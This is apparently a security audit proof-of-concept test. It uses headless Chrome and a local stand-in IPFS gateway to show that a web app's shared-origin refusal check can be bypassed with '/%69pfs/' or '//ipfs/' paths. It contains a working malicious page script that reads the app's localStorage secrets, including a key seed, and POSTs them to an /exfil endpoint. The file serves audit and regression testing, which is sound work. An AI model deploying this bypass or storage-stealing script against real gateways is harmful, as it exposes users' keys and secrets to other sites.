// Headless Chrome, the real page. The round-2 fix R-8 refuses to run when location.pathname matches
// /^\/(ipfs|ipns)\//. The browser keeps the path as typed, while gateways route on a decoded and
// normalized path: Go's net/http (the IPFS reference gateway) unescapes path segments before it
// matches routes, and nginx in front of a gateway merges slashes by default. So the same page, same
// CID, opened as  /%69pfs/<CID>/  or  //ipfs/<CID>/  passes the check, runs on the gateway's shared
// origin and keeps its secrets there: any other IPFS site on that gateway reads them.
// (Other shared-origin hosts are not covered at all: Arweave gateways, Swarm /bzz/ paths, project
// pages under one user domain.)
//
// The stand-in gateway here decodes and merges slashes as described; /ipfs/<A>/ is the page,
// /ipfs/<B>/ an unrelated site that reads localStorage.
//
// Run: node --test audit3/client/poc-path-gateway-check-bypass.test.mjs   (needs google-chrome)
// Local ports 18910-18914 and 9362 (DevTools).
// This PoC asserts the bad behaviour; it fails once the fix is in place.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { existsSync, readFileSync } from "node:fs";
import { join, extname } from "node:path";
import { startStack, sleep } from "./_chrome.mjs";

const A = "bafybeitidelockpagecidaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const B = "bafybeiunrelatedsitecidbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
const GW = 18914;
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".wasm": "application/wasm" };
const EVIL = `<!doctype html><meta charset="utf-8"><title>cats</title><body>cats<script>
const got = {}; for (let i = 0; i < localStorage.length; i++) { const k = localStorage.key(i); if (k.startsWith("tidelock/")) got[k] = localStorage.getItem(k); }
fetch("/exfil", { method: "POST", body: JSON.stringify(got) });
</script>`;

test("the shared-origin refusal is bypassed by an encoded or doubled slash path", { timeout: 240_000 }, async () => {
  // The real test network description, so the IceRoot core can make a key for it.
  const net = JSON.parse(readFileSync(new URL("../../config/iceroot-testnet.network.json", import.meta.url), "utf8"));
  const s = await startStack({ base: 18910, cdp: 9362, configPatch: (c) => ({ ...c, ice: { ...c.ice, network: net, chainId: net.chainId, genesisHash: net.genesisHash } }) });
  let exfil = null;
  const gw = createServer((req, res) => {
    // How the gateway routes: segments unescaped, repeated slashes merged.
    const path = decodeURIComponent(req.url.split("?")[0]).replace(/\/{2,}/g, "/");
    if (path === "/exfil") { let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => { exfil = JSON.parse(b); res.end("ok"); }); return; }
    if (path.startsWith(`/ipfs/${B}/`)) { res.setHeader("content-type", "text/html"); return res.end(EVIL); }
    if (path.startsWith(`/ipfs/${A}/`)) {
      const f = join(s.dist, path.slice(`/ipfs/${A}/`.length) || "index.html");
      if (!existsSync(f)) { res.statusCode = 404; return res.end(); }
      res.setHeader("content-type", TYPES[extname(f)] ?? "application/octet-stream");
      return res.end(readFileSync(f));
    }
    res.statusCode = 404;
    res.end();
  });
  await new Promise((r) => gw.listen(GW, "127.0.0.1", r));
  try {
    const p = await s.tab();
    // Control: the plain path is refused.
    await p.goto(`http://127.0.0.1:${GW}/ipfs/${A}/`);
    await s.waitFor(async () => /Could not start: open this page from its own origin/.test(await p.js(`document.getElementById("start-hint").textContent`)), "the plain path refused");

    const results = {};
    for (const variant of [`/%69pfs/${A}/`, `//ipfs/${A}/`]) {
      await p.goto(`http://127.0.0.1:${GW}${variant}`);
      await s.waitFor(() => p.js(`!document.getElementById("network").hidden`), `the page runs at ${variant}`);
      const path = await p.js("location.pathname");
      // The user picks the test key: its seed goes to the gateway origin's storage.
      await p.js(`document.querySelector('#ice-mode button[data-mode="key"]').click(); true`);
      await s.waitFor(() => p.js(`(document.querySelectorAll("#test-key .v")[0]?.textContent ?? "").startsWith("tice1")`), "the test key", 60_000);
      const seed = JSON.parse(await p.js(`localStorage.getItem("tidelock/v1/testSeed")`));
      results[variant] = { path, seed };
      // Another IPFS site on the same gateway.
      exfil = null;
      await p.goto(`http://127.0.0.1:${GW}/ipfs/${B}/`);
      await s.waitFor(() => exfil, "the other site's report");
      assert.equal(JSON.parse(exfil["tidelock/v1/testSeed"]), seed, `${variant}: another site on the gateway read the seed`);
      await p.js(`localStorage.clear(); true`);
    }
    for (const [v, r] of Object.entries(results)) console.log(`${v} -> location.pathname ${r.path}: page ran, seed ${r.seed.slice(0, 8)}… readable by /ipfs/<other>/`);
  } finally {
    gw.close();
    s.close();
  }
});
